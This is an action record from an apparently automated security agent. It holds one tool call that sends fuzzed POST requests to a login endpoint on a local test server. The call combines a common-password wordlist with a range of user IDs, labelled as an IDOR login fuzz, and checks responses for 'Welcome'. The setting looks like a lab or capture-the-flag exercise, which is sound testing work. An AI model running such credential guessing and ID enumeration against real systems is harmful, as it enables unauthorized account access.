# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"password":"{{list::row(test|password|123456|admin|john|doe|pass|1234|qwerty|letmein|trading|secret|welcome|monkey|dragon|abc123|test123|password1|admin123|root)}}","user_id":"{{list::row(10031|10033|10030|10034|10029|10035|10028|10036|10027|10037|10026|10038|10025|10039|10024|10040|10023|10041|10022|10042)}}","username":"test"},"fuzztag":true,"keyword":"Welcome","max-requests":20,"method":"POST","url":"http://127.0.0.1:32768/password/test"},"identifier":"idor_login_fuzz"}
```

